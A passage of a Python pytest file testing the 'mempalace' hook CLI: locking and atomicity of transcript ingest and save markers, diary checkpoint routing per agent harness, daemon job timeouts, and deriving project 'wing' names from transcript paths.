        release_owner.wait(5)
        return True

    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._ingest_transcript", side_effect=slow_ingest),
    ):
        owner = threading.Thread(
            target=hooks_cli_mod._ingest_if_due, args=("s", 15, "t.jsonl"), name="owner"
        )
        contender = threading.Thread(target=hooks_cli_mod._ingest_if_due, args=("s", 15, "t.jsonl"))
        owner.start()
        try:
            assert owner_dispatching.wait(5)
            started = time.perf_counter()
            contender.start()
            contender.join(0.4)
            waited = time.perf_counter() - started
            assert not contender.is_alive(), "contender blocked behind the owner"
            assert waited < 0.4
            assert not (tmp_path / "s_last_ingest").exists()  # owner still dispatching
        finally:
            release_owner.set()
            owner.join(5)
            if contender.ident is not None:
                contender.join(5)
    assert calls == ["owner"]
    assert (tmp_path / "s_last_ingest").read_text(encoding="utf-8") == "15"


def test_ingest_claim_is_atomic_between_foreground_and_child(tmp_path):
    """Two dispatchers for the same mark: the second waits for the first to
    record its mine, then skips. A check-then-dispatch without the marker lock
    lets both through."""
    import threading

    first_dispatching = threading.Event()
    release_first = threading.Event()
    calls = []

    def slow_ingest(path):
        calls.append(threading.current_thread().name)
        if threading.current_thread().name == "first":
            first_dispatching.set()
            release_first.wait(5)
        return True

    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._ingest_transcript", side_effect=slow_ingest),
    ):
        first = threading.Thread(
            target=hooks_cli_mod._ingest_if_due, args=("s", 15, "t.jsonl"), name="first"
        )
        second = threading.Thread(
            target=hooks_cli_mod._ingest_if_due, args=("s", 15, "t.jsonl"), name="second"
        )
        first.start()
        assert first_dispatching.wait(5)
        second.start()
        second.join(0.3)
        release_first.set()
        first.join(5)
        second.join(5)
    assert calls == ["first"]
    assert (tmp_path / "s_last_ingest").read_text(encoding="utf-8") == "15"


def test_session_end_cleanup_drops_the_ingest_marker(tmp_path):
    (tmp_path / "s_last_save").write_text("30", encoding="utf-8")
    (tmp_path / "s_last_ingest").write_text("30", encoding="utf-8")
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        hooks_cli_mod._clear_session_last_save("s")
    assert not (tmp_path / "s_last_save").exists()
    assert not (tmp_path / "s_last_ingest").exists()


def test_ingest_transcript_reports_already_running_mine_as_dispatched(tmp_path):
    """A live mine already holding the target's slot is in-flight work."""
    transcript = tmp_path / "session.jsonl"
    transcript.write_text("x" * 200)
    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._claim_mine_slot", return_value=None),
        patch("mempalace.hooks_cli._mine_already_running", return_value=True),
        patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen,
    ):
        assert hooks_cli_mod._ingest_transcript(str(transcript)) is True
    mock_popen.assert_not_called()


def test_ingest_transcript_unreclaimable_slot_is_not_in_flight(tmp_path):
    """A stale slot that cannot be removed also makes ``_spawn_mine`` skip,
    but no mine runs, so a failed diary beside it must still retry."""
    transcript = tmp_path / "session.jsonl"
    transcript.write_text("x" * 200)
    pid_dir = tmp_path / "mine_pids"
    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir),
        patch("mempalace.hooks_cli._mine_already_running", return_value=False),
        patch(
            "mempalace.hooks_cli._create_mine_slot_with_placeholder", side_effect=FileExistsError
        ),
        patch.object(Path, "unlink", side_effect=PermissionError("locked")),
        patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen,
    ):
        assert hooks_cli_mod._ingest_transcript(str(transcript)) is False
    mock_popen.assert_not_called()


def test_ingest_transcript_reports_failed_daemon_submit_as_not_dispatched(tmp_path):
    """The daemon job carries a dedupe key, so the next Stop may resubmit."""
    transcript = tmp_path / "session.jsonl"
    transcript.write_text("x" * 200)

    class Routing:
        blocked = False
        use_daemon = True

    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._current_hook_write_routing", return_value=Routing()),
        patch("mempalace.hooks_cli._submit_daemon_job", side_effect=RuntimeError("down")),
    ):
        assert hooks_cli_mod._ingest_transcript(str(transcript)) is False


def test_save_marker_never_moves_backwards(tmp_path):
    """An older checkpoint child finishing late must not undo a newer marker,
    or the next Stop re-fires a save that already happened."""
    marker = tmp_path / "s_last_save"
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        hooks_cli_mod._advance_save_marker("s", 40)
        hooks_cli_mod._advance_save_marker("s", 30)
        assert marker.read_text(encoding="utf-8") == "40"
        hooks_cli_mod._advance_save_marker("s", 50)
        assert marker.read_text(encoding="utf-8") == "50"


def test_save_marker_compare_and_write_is_atomic_across_writers(tmp_path):
    """An older child reads the marker, a newer Stop writes 45, then the old
    child writes 30: without a lock around read-compare-write the marker goes
    backwards and the next Stop re-fires a save."""
    import threading

    (tmp_path / "s_last_save").write_text("15", encoding="utf-8")
    real_read = hooks_cli_mod._read_save_marker
    old_child_has_read = threading.Event()
    release_old_child = threading.Event()

    def slow_read(marker):
        value = real_read(marker)
        if threading.current_thread().name == "old-child":
            old_child_has_read.set()
            release_old_child.wait(5)
        return value

    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._read_save_marker", side_effect=slow_read),
    ):
        old = threading.Thread(
            target=hooks_cli_mod._advance_save_marker, args=("s", 30), name="old-child"
        )
        new = threading.Thread(target=hooks_cli_mod._advance_save_marker, args=("s", 45))
        old.start()
        assert old_child_has_read.wait(5)
        new.start()
        new.join(0.3)
        release_old_child.set()
        old.join(5)
        new.join(5)
    assert (tmp_path / "s_last_save").read_text(encoding="utf-8") == "45"


def _old_marker_writer(state_dir, has_read, release):
    """Spawned writer: take the real marker lock, read, pause, then write 30."""
    hooks_cli_mod.STATE_DIR = Path(state_dir)
    real_read = hooks_cli_mod._read_save_marker

    def read_then_pause(marker):
        value = real_read(marker)
        has_read.set()
        release.wait(10)
        return value

    hooks_cli_mod._read_save_marker = read_then_pause
    hooks_cli_mod._advance_save_marker("s", 30)


def _new_marker_writer(state_dir):
    hooks_cli_mod.STATE_DIR = Path(state_dir)
    hooks_cli_mod._advance_save_marker("s", 45)


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX flock follows the inode")
def test_session_end_cleanup_keeps_the_marker_lock_a_writer_still_holds(tmp_path):
    """A checkpoint child can outlive SessionEnd. If cleanup unlinks the lock
    file, a new writer locks a fresh inode and runs beside the old child,
    which then rolls the marker back from 45 to 30."""
    import multiprocessing

    ctx = multiprocessing.get_context("spawn")
    has_read = ctx.Event()
    release = ctx.Event()
    (tmp_path / "s_last_save").write_text("15", encoding="utf-8")
    old = ctx.Process(target=_old_marker_writer, args=(str(tmp_path), has_read, release))
    new = ctx.Process(target=_new_marker_writer, args=(str(tmp_path),))
    try:
        old.start()
        assert has_read.wait(30), "old writer never took the lock"
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            hooks_cli_mod._clear_session_last_save("s")
        new.start()
        new.join(3)  # with the lock kept, it waits here for the old writer
        release.set()
        old.join(30)
        new.join(30)
        assert old.exitcode == 0 and new.exitcode == 0
    finally:
        release.set()
        for proc in (old, new):
            if proc.is_alive():
                proc.terminate()
            if proc.pid is not None:
                proc.join(5)
    assert (tmp_path / "s_last_save").read_text(encoding="utf-8") == "45"


def test_ingest_transcript_reports_spawn_failure_as_not_dispatched(tmp_path):
    transcript = tmp_path / "session.jsonl"
    transcript.write_text("x" * 200)
    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"),
        patch("mempalace.hooks_cli.subprocess.Popen", side_effect=OSError("boom")),
    ):
        assert hooks_cli_mod._ingest_transcript(str(transcript)) is False


# --- #1693: hook checkpoints must be discoverable by diary_read ---


def test_diary_agent_for_harness_maps_known_harnesses():
    assert _diary_agent_for_harness("claude-code") == "claude"
    assert _diary_agent_for_harness("codex") == "codex"


def test_diary_agent_for_harness_unknown_falls_back_to_name():
    """A future harness must never collapse to the legacy 'session-hook'
    identity, which no diary_read(agent_name=...) call ever matches (#1693)."""
    assert _diary_agent_for_harness("cursor") == "cursor"
    for harness in ("claude-code", "codex", "cursor", "gemini"):
        assert _diary_agent_for_harness(harness) != "session-hook"


def test_dsh_harness_is_accepted_and_reads_diary_under_its_own_name():
    """The DeepSeek Harness plugin drives `hook run --harness dsh`.

    DSH supplies its own transcript (its on-disk session logs are
    zstd-compressed and unreadable outside the harness), so `dsh` needs nothing
    beyond being a recognised harness: the same input shape as Claude Code, and
    a diary identity a `diary_read(agent_name="dsh")` call can actually find.
    """
    parsed = hooks_cli_mod._parse_harness_input(
        {"session_id": "session-x", "transcript_path": "/tmp/t.jsonl"},
        "dsh",
    )
    assert parsed == {
        "session_id": "session-x",
        "stop_hook_active": False,
        "transcript_path": "/tmp/t.jsonl",
    }
    assert _diary_agent_for_harness("dsh") == "dsh"
    assert "dsh" in hooks_cli_mod.SUPPORTED_HARNESSES


@pytest.mark.parametrize(
    "harness,expected_agent",
    [("claude-code", "claude"), ("codex", "codex"), ("dsh", "dsh")],
)
def test_stop_hook_files_checkpoint_under_harness_agent(tmp_path, harness, expected_agent):
    """The Stop hook must file checkpoints under the agent identity that the
    session's harness reads with, not the legacy hardcoded 'session-hook'
    (#1693)."""
    # _save_diary_direct is mocked below, so the transcript format is irrelevant
    # here: _count_human_messages counts both harness shapes, and we assert only
    # the harness -> agent_name routing, not transcript parsing.
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    with patch(
        "mempalace.hooks_cli._save_diary_direct",
        return_value={"drawers_filed": 1, "messages_folded": 5, "themes": []},
    ) as mock_save:
        _capture_hook_output(
            hook_stop,
            {"session_id": "test", "stop_hook_active": False, "transcript_path": str(transcript)},
            harness=harness,
            state_dir=tmp_path,
        )
    assert mock_save.call_args.kwargs["agent_name"] == expected_agent


def test_stop_hook_checkpoint_visible_to_diary_read(monkeypatch, config, palace_path, kg, tmp_path):
    """End-to-end regression for #1693: a checkpoint written by the Stop hook
    save path is discoverable via diary_read under the harness agent identity,
    and is not siloed under the legacy 'session-hook' identity."""
    import chromadb

    from mempalace import mcp_server
    from mempalace.mcp_server import tool_diary_read

    monkeypatch.setattr(mcp_server, "_config", config)
    monkeypatch.setattr(mcp_server, "_get_kg", lambda *a, **kw: kg)
    client = chromadb.PersistentClient(path=palace_path)
    client.get_or_create_collection("mempalace_drawers", metadata={"hnsw:space": "cosine"})
    del client

    transcript = tmp_path / "session.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(5)],
    )

    spawned = {}

    def _fake_popen(cmd, **kwargs):
        spawned["cmd"] = list(cmd)

        class _Proc:
            pid = os.getpid()

        return _Proc()

    agent = _diary_agent_for_harness("claude-code")
    with patch("mempalace.hooks_cli.subprocess.Popen", _fake_popen):
        res = _save_diary_direct(str(transcript), "sess1", wing="wing_.claude", agent_name=agent)
    assert res.get("checkpoint_queued") is True
    assert res["drawers_filed"] == 0
    argv = " ".join(spawned["cmd"])
    assert "run_detached_diary_checkpoint" in argv
    assert "CHECKPOINT" not in argv

    # The child starts the transcript mine only after the diary entry is filed.
    filed_before_ingest = []

    def _ingest(path):
        filed_before_ingest.append(tool_diary_read(agent_name="claude").get("total", 0) >= 1)

    with (
        patch("mempalace.hooks_cli._ingest_transcript", side_effect=_ingest) as ingest,
        patch("mempalace.hooks_cli._maybe_auto_ingest"),
    ):
        hooks_cli_mod.run_detached_diary_checkpoint(spawned["cmd"][-1])
    ingest.assert_called_once_with(str(transcript))
    assert filed_before_ingest == [True]

    visible = tool_diary_read(agent_name="claude")
    assert visible.get("total", 0) >= 1
    assert "CHECKPOINT" in visible["entries"][0]["content"]

    # The legacy identity no longer captures hook checkpoints.
    legacy = tool_diary_read(agent_name="session-hook")
    assert legacy.get("entries") == []


def test_stop_foreground_does_not_import_mcp_server(tmp_path):
    """The default Stop path must stay inside the 500ms budget.

    Importing mempalace.mcp_server alone is about half a second. The
    foreground queues a detached child and must not import it.
    """
    import time

    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    removed = {
        key: sys.modules.pop(key)
        for key in list(sys.modules)
        if key == "mempalace.mcp_server" or key.startswith("mempalace.mcp_server.")
    }
    try:
        started = time.perf_counter()
        result = _capture_hook_output(
            hook_stop,
            {
                "session_id": "budget",
                "stop_hook_active": False,
                "transcript_path": str(transcript),
            },
            state_dir=tmp_path,
        )
        elapsed = time.perf_counter() - started
        assert "mempalace.mcp_server" not in sys.modules
        assert "checkpoint queued" in result["systemMessage"]
        assert elapsed < 0.5, f"foreground stop took {elapsed:.3f}s"
    finally:
        sys.modules.update(removed)


def test_stop_leaves_the_mines_to_a_queued_checkpoint(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    queued = {"drawers_filed": 0, "messages_folded": 3, "checkpoint_queued": True}
    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=queued),
        patch("mempalace.hooks_cli._ingest_transcript") as ingest,
        patch("mempalace.hooks_cli._maybe_auto_ingest") as auto_ingest,
    ):
        _capture_hook_output(
            hook_stop,
            {"session_id": "q", "stop_hook_active": False, "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    ingest.assert_not_called()
    auto_ingest.assert_not_called()
    # The child advances the marker once it has filed, not the foreground.
    assert not (tmp_path / "q_last_save").exists()


def test_queue_reports_nothing_when_no_child_started(tmp_path):
    with (
        patch.object(hooks_cli_mod, "STATE_DIR", tmp_path),
        patch.object(hooks_cli_mod, "_MINE_PID_DIR", tmp_path / "mine_pids"),
        patch("mempalace.hooks_cli._claim_mine_slot", return_value=None),
        patch("mempalace.hooks_cli.subprocess.Popen") as popen,
    ):
        assert hooks_cli_mod._queue_diary_checkpoint({"session_id": "s", "entry": "x"}) is False
    popen.assert_not_called()


def test_checkpoint_child_waits_out_a_held_palace_lock(tmp_path):
    from mempalace.daemon import LOCK_REFUSAL_ERROR_CLASS

    refused = {"success": False, "error": "busy", "error_class": LOCK_REFUSAL_ERROR_CLASS}
    filed = {"success": True, "entry_id": "e1"}
    with (
        patch.object(hooks_cli_mod, "STATE_DIR", tmp_path),
        patch("mempalace.mcp_server.tool_diary_write", side_effect=[refused, refused, filed]) as w,
        patch("mempalace.hooks_cli.time.sleep") as sleep,
    ):
        ok = hooks_cli_mod._apply_diary_checkpoint(
            {"entry": "CHECKPOINT:x", "session_id": "s", "exchange_count": 15}
        )
    assert ok is True
    assert w.call_count == 3
    assert sleep.call_count == 2
    assert (tmp_path / "s_last_save").read_text(encoding="utf-8") == "15"


def test_checkpoint_child_takes_writer_lock_on_sqlite_exact(tmp_path, monkeypatch):
    """Issue #2884: the Stop/PreCompact checkpoint must write on sqlite_exact.

    ``_apply_diary_checkpoint`` calls ``tool_diary_write`` in-process rather
    than through a stdio MCP round trip, so without taking the writer lease
    ``_get_collection`` opens sqlite_exact read-only and every checkpoint fails
    with "attempt to write a readonly database".
    """
    from mempalace import mcp_server as mcp
    from mempalace.config import MempalaceConfig

    palace_dir = tmp_path / "palace"
    monkeypatch.setenv("MEMPALACE_BACKEND", "sqlite_exact")
    monkeypatch.setattr(mcp, "_config", MempalaceConfig(palace_path=palace_dir))

    # A mine (or a prior writer-locked call) has already created the DB.
    ok, _reason = mcp._acquire_mcp_writer_lock()
    assert ok
    try:
        seeded = mcp.tool_diary_write(
            agent_name="claude", entry="seed", topic="seed", wing="wing_test"
        )
    finally:
        mcp._release_mcp_writer_lock()
    assert seeded.get("success"), seeded

    # A fresh hook child holds no lease and has no cached writable handle.
    mcp._collection_cache = None
    mcp._client_cache = None
    mcp._collection_cache_backend = None
    mcp._collection_cache_palace = None

    ok = hooks_cli_mod._apply_diary_checkpoint(
        {
            "entry": "CHECKPOINT:regression",
            "agent_name": "claude",
            "topic": "checkpoint",
            "wing": "wing_test",
            "session_id": "sess-2884",
            "exchange_count": 3,
        }
    )
    assert ok is True
    assert (hooks_cli_mod.STATE_DIR / "sess-2884_last_save").read_text(encoding="utf-8") == "3"

    visible = mcp.tool_diary_read(agent_name="claude")
    assert any("CHECKPOINT:regression" in e["content"] for e in visible["entries"])


def test_daemon_available_probe_stays_under_hook_budget(tmp_path, monkeypatch):
    import socket
    import threading
    import time

    from mempalace import daemon

    monkeypatch.setenv(daemon.STATE_ROOT_ENV, str(tmp_path / "daemon-state"))
    palace = tmp_path / "palace"
    palace.mkdir()
    monkeypatch.setenv("MEMPALACE_PALACE_PATH", str(palace))
    server = socket.socket()
    server.bind(("127.0.0.1", 0))
    server.listen(1)
    port = server.getsockname()[1]

    def _hang():
        try:
            conn, _addr = server.accept()
            time.sleep(2)
            conn.close()
        except OSError:
            pass

    threading.Thread(target=_hang, daemon=True).start()
    try:
        daemon.ensure_token(str(palace))
        endpoint = daemon.state_dir(str(palace)) / "endpoint.json"
        endpoint.write_text(
            json.dumps({"host": "127.0.0.1", "port": port, "pid": os.getpid()}),
            encoding="utf-8",
        )
        started = time.perf_counter()
        available = hooks_cli_mod._daemon_available()
        elapsed = time.perf_counter() - started
    finally:
        server.close()

    assert available is False
    assert daemon.HOOK_PROBE_TIMEOUT <= 0.15
    assert elapsed < 0.5, f"hook probe took {elapsed:.3f}s"
    assert elapsed < daemon.HOOK_PROBE_TIMEOUT + 0.2


def test_save_diary_direct_daemon_opt_in_submits_job(tmp_path):
    transcript = tmp_path / "session.jsonl"
    palace_dir = tmp_path / "palace"
    palace_dir.mkdir()
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"message {i}"}} for i in range(3)],
    )
    env = {"MEMPALACE_HOOKS_DAEMON": "yes", "MEMPALACE_PALACE_PATH": str(palace_dir)}
    job = {"id": "job", "state": "succeeded", "result": {"success": True, "entry_id": "e1"}}

    with patch.dict("os.environ", env):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._daemon_available", return_value=True):
                with patch("mempalace.daemon.submit_job", return_value=job) as mock_submit:
                    result = _save_diary_direct(
                        str(transcript),
                        "sess1",
                        wing="wing_project",
                        agent_name="claude",
                    )

    assert result["drawers_filed"] == 1
    assert result["messages_folded"] == 3
    mock_submit.assert_called_once()
    assert mock_submit.call_args.args[0] == "diary_write"
    payload = mock_submit.call_args.args[1]
    assert payload["agent_name"] == "claude"
    assert payload["wing"] == "wing_project"
    assert payload["topic"] == "checkpoint"
    assert (tmp_path / "last_checkpoint").exists()


def test_save_diary_daemon_lock_deferral_does_not_stall_the_hook(tmp_path):
    """A refused job is deferred, not failed (#2014), so it is never terminal
    while the holder lives.

    This path waits on purpose -- a real diary write takes its time -- but it
    waits for a state that a parked job cannot reach. Without
    stop_on_lock_deferral it burns its whole 30s timeout on every session stop
    and then reports a submission failure that never happened: the entry is
    queued and the daemon files it once the lock frees."""
    transcript = tmp_path / "t.jsonl"
    palace_dir = tmp_path / "palace"
    palace_dir.mkdir()
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"message {i}"}} for i in range(3)],
    )
    env = {"MEMPALACE_HOOKS_DAEMON": "yes", "MEMPALACE_PALACE_PATH": str(palace_dir)}
    parked = {
        "id": "job-parked",
        "state": "queued",
        "error": {
            "error_class": "LockHeldByOtherProcess",
            "message": "palace /p is held by PID 999 (mempalace-mcp)",
        },
        "result": None,
    }

    with patch.dict("os.environ", env):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._daemon_available", return_value=True):
                with patch("mempalace.daemon.submit_job", return_value=parked) as mock_submit:
                    with patch("mempalace.hooks_cli._log") as mock_log:
                        result = _save_diary_direct(
                            str(transcript), "sess1", wing="wing_project", agent_name="claude"
                        )

    # The hook must ask the daemon to hand a parked job straight back.
    assert mock_submit.call_args.kwargs["stop_on_lock_deferral"] is True

    assert result["drawers_filed"] == 0  # nothing filed yet -- the daemon still owes the write
    assert not (tmp_path / "last_checkpoint").exists()  # and it must not be acked

    logged = " ".join(str(c.args[0]) for c in mock_log.call_args_list)
    assert "deferred" in logged
    assert "PID 999" in logged
    assert "Daemon diary checkpoint failed" not in logged, "a parked job is not a failure"


def test_save_diary_daemon_wait_timeout_is_logged_as_still_queued(tmp_path):
    """The daemon runs one job at a time, so a SessionEnd checkpoint submitted
    while a mine from an earlier Stop hook still runs waits behind it, often for
    longer than the 30s this path waits. The job is not failed: the daemon files
    the entry once the mine ends, so the hook must not log a failure, must not
    write the entry itself, and must not ack a checkpoint not yet filed (#2757)."""
    from mempalace.daemon import DaemonWaitTimeout

    transcript = tmp_path / "t.jsonl"
    palace_dir = tmp_path / "palace"
    palace_dir.mkdir()
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"message {i}"}} for i in range(3)],
    )
    env = {"MEMPALACE_HOOKS_DAEMON": "yes", "MEMPALACE_PALACE_PATH": str(palace_dir)}

    with patch.dict("os.environ", env):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._daemon_available", return_value=True):
                with patch(
                    "mempalace.daemon.submit_job",
                    side_effect=DaemonWaitTimeout("job-behind-mine", "queued"),
                ) as mock_submit:
                    with patch("mempalace.hooks_cli._queue_diary_checkpoint") as mock_queue:
                        with patch("mempalace.hooks_cli._log") as mock_log:
                            result = _save_diary_direct(
                                str(transcript), "sess1", wing="wing_project", agent_name="claude"
                            )

    mock_submit.assert_called_once()
    mock_queue.assert_not_called()  # the daemon holds the entry; a second write would duplicate it
    assert result["drawers_filed"] == 0
    assert not (tmp_path / "last_checkpoint").exists()

    logged = " ".join(str(c.args[0]) for c in mock_log.call_args_list)
    assert "Daemon diary checkpoint still queued: job job-behind-mine" in logged
    assert "failed" not in logged


# --- hook_session_start ---


def test_session_start_passes_through(tmp_path):
    result = _capture_hook_output(
        hook_session_start,
        {"session_id": "test"},
        state_dir=tmp_path,
    )
    assert result == {}


# --- hook_precompact ---


def test_precompact_allows(tmp_path):
    result = _capture_hook_output(
        hook_precompact,
        {"session_id": "test"},
        state_dir=tmp_path,
    )
    assert result == {}


# --- _wing_from_transcript_path ---


def test_wing_from_transcript_path_extracts_project():
    path = "/home/jp/.claude/projects/-home-jp-Projects-memorypalace/session.jsonl"
    assert _wing_from_transcript_path(path) == "memorypalace"


def test_wing_from_transcript_path_fallback():
    assert _wing_from_transcript_path("/some/random/path.jsonl") == "sessions"


def test_wing_from_transcript_path_windows_backslashes():
    path = "C:\\Users\\jp\\.claude\\projects\\-home-jp-Projects-myapp\\session.jsonl"
    assert _wing_from_transcript_path(path) == "myapp"


def test_wing_from_transcript_path_lowercases():
    path = "/home/jp/.claude/projects/-home-jp-Projects-MyProject/session.jsonl"
    assert _wing_from_transcript_path(path) == "myproject"


def test_wing_from_transcript_path_non_projects_layout():
    # Linux user with code under ~/dev/. The encoded form ``dev-MemPalace-mempalace``
    # is ambiguous between ``~/dev/MemPalace/mempalace/`` (project = mempalace) and
    # ``~/dev/MemPalace-mempalace/`` (hyphenated single-name project). With no JSONL
    # cwd to disambiguate, we preserve all post-``dev-`` segments rather than silently
    # truncating to the last token (which would drop ``MemPalace`` here and collide
    # with any other ``-mempalace`` leaf elsewhere on the system).
    path = "/home/igor/.claude/projects/-home-igor-dev-MemPalace-mempalace/session.jsonl"
    assert _wing_from_transcript_path(path) == "mempalace_mempalace"


def test_wing_from_transcript_path_macos_users_layout():
    # macOS ~/ layout without a Projects/ segment — single-token project name
    # so the heuristic produces the same result as the leaf-only approach.
    path = "/Users/alice/.claude/projects/-Users-alice-code-MyApp/session.jsonl"
    assert _wing_from_transcript_path(path) == "myapp"


def test_wing_from_transcript_path_nested_deep():
    # Deep tree: ``-home-bob-work-clients-acme-frontend``. Without JSONL cwd we
    # can't tell whether ``frontend`` is the project, ``acme-frontend`` is a
    # hyphenated project, or the project lives several levels in. Strip the
    # user-home and one common parent (``work-``), then keep the remaining
    # path as the wing — collision-safe even if multiple clients have a
    # ``frontend/`` subdir.
    path = "/home/bob/.claude/projects/-home-bob-work-clients-acme-frontend/session.jsonl"
    assert _wing_from_transcript_path(path) == "clients_acme_frontend"


# --- _wing_from_transcript_path: hyphenated project names (issue #1410) ---


def test_wing_from_transcript_path_hyphenated_claude_code():
    """Regression: ``claude-code`` was truncated to ``wing_code`` (#1410)."""
    path = "/Users/me/.claude/projects/-Users-me-claude-code/abc.jsonl"
    assert _wing_from_transcript_path(path) == "claude_code"


def test_wing_from_transcript_path_hyphenated_react_native():
    """Regression: ``react-native`` was truncated to ``wing_native`` (#1410)."""
    path = "/Users/me/.claude/projects/-Users-me-react-native/abc.jsonl"
    assert _wing_from_transcript_path(path) == "react_native"


def test_wing_from_transcript_path_no_collision_between_hyphenated_siblings():
    """Regression: ``customer-portal`` and ``admin-portal`` both truncated to
    ``wing_portal`` under the old heuristic, merging diary entries from two
    independent projects into one wing (#1410)."""
    customer = _wing_from_transcript_path(
        "/Users/me/.claude/projects/-Users-me-customer-portal/abc.jsonl"
    )
    admin = _wing_from_transcript_path(
        "/Users/me/.claude/projects/-Users-me-admin-portal/abc.jsonl"
    )
    assert customer == "customer_portal"
    assert admin == "admin_portal"
    assert customer != admin


def test_wing_from_transcript_path_strips_parent_dir_with_hyphenated_project():
    """Reporter's example: ``-home-alice-projects-react-native`` should keep
    the full project name after stripping the ``projects-`` parent (#1410)."""
    path = "/home/alice/.claude/projects/-home-alice-projects-react-native/abc.jsonl"
    assert _wing_from_transcript_path(path) == "react_native"


def test_wing_from_transcript_path_fallback_collapses_worktree():
    """Regression: the fallback path (no cwd in the JSONL) left the flattened
    ``--claude-worktrees-<wt>`` segment in the encoded folder name, giving every
    worktree its own wing where the primary cwd-based path already collapses
    it to <project> (#2388)."""
    worktree_path = (
        "/Users/u/.claude/projects/"
        "-Users-u-projects-gsd-core--claude-worktrees-hardcore-wilbur-48691a/x.jsonl"
    )
    non_worktree_path = "/Users/u/.claude/projects/-Users-u-projects-gsd-core/x.jsonl"
    assert _wing_from_transcript_path(worktree_path) == "gsd_core"
    assert _wing_from_transcript_path(non_worktree_path) == "gsd_core"


def test_wing_from_transcript_path_fallback_collapses_dot_worktrees():
    """``<project>/.worktrees/<wt>`` flattens to ``--worktrees-<wt>``; before the
    fix the fallback kept the worktree slug, so every branch got its own wing."""
    worktree_path = "/Users/u/.claude/projects/-Users-u-dev-webui-app--worktrees-737-list-table-drop-unused/x.jsonl"
    assert _wing_from_transcript_path(worktree_path) == "webui_app"


# --- _wing_from_transcript_path: cwd-from-JSONL primary path ---


def test_wing_from_transcript_path_cwd_collapses_dot_worktrees(tmp_path):
    """A cwd inside ``<project>/.worktrees/<wt>`` files under <project>, same as
    ``.claude/worktrees/``."""
    project_dir = tmp_path / "-Users-me-dev-webui-app--worktrees-42-fix-login"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    transcript.write_text(
        '{"type":"user","cwd":"/Users/me/dev/webui-app/.worktrees/42-fix-login","content":"hi"}\n',
        encoding="utf-8",
    )
    assert _wing_from_transcript_path(str(transcript)) == "webui_app"


def test_wing_from_transcript_path_uses_cwd_from_jsonl(tmp_path):
    """When the JSONL records ``cwd``, the leaf segment of cwd is the wing —
    even if the encoded folder name would have produced a different (and
    noisier) wing."""
    # Encoded folder says ``-home-igor-dev-MemPalace-mempalace`` (would yield
    # ``wing_mempalace_mempalace`` via fallback), but cwd is the truth.
    project_dir = tmp_path / "-home-igor-dev-MemPalace-mempalace"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    transcript.write_text(
        '{"type":"queue-operation","operation":"enqueue","timestamp":"2026-05-09T00:00:00Z"}\n'
        '{"type":"user","cwd":"/home/igor/dev/MemPalace/mempalace","content":"hi"}\n',
        encoding="utf-8",
    )
    assert _wing_from_transcript_path(str(transcript)) == "mempalace"


def test_wing_from_transcript_path_cwd_with_hyphenated_project(tmp_path):
    """cwd primary path correctly handles hyphenated project names without
    truncation."""
    project_dir = tmp_path / "-Users-me-claude-code"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    transcript.write_text(
        '{"type":"user","cwd":"/Users/me/git/claude-code","content":"hi"}\n',
        encoding="utf-8",
    )
    assert _wing_from_transcript_path(str(transcript)) == "claude_code"


def test_wing_from_transcript_path_cwd_skips_lines_without_cwd(tmp_path):
    """Lines that lack ``cwd`` (queue-operation, etc.) are skipped; the first
    line that records cwd wins."""
    project_dir = tmp_path / "-Users-me-foo"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    lines = [
        '{"type":"queue-operation","operation":"enqueue"}',
        '{"type":"queue-operation","operation":"dequeue"}',
        '{"type":"queue-operation","operation":"complete"}',
        '{"type":"tool_use","cwd":"/Users/me/work/real-project","content":"ok"}',
        '{"type":"user","cwd":"/Users/me/somewhere-else","content":"later"}',
    ]
    transcript.write_text("\n".join(lines) + "\n", encoding="utf-8")
    # First cwd record wins (line 4, real-project).
    assert _wing_from_transcript_path(str(transcript)) == "real_project"


def test_wing_from_transcript_path_cwd_falls_back_when_no_cwd_in_jsonl(tmp_path):
    """If no JSONL line has cwd, fall through to the encoded-folder heuristic."""
    project_dir = tmp_path / "-Users-me-no-cwd-project"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    transcript.write_text(
        '{"type":"queue-operation","operation":"enqueue"}\n'
        '{"type":"queue-operation","operation":"complete"}\n',
        encoding="utf-8",
    )
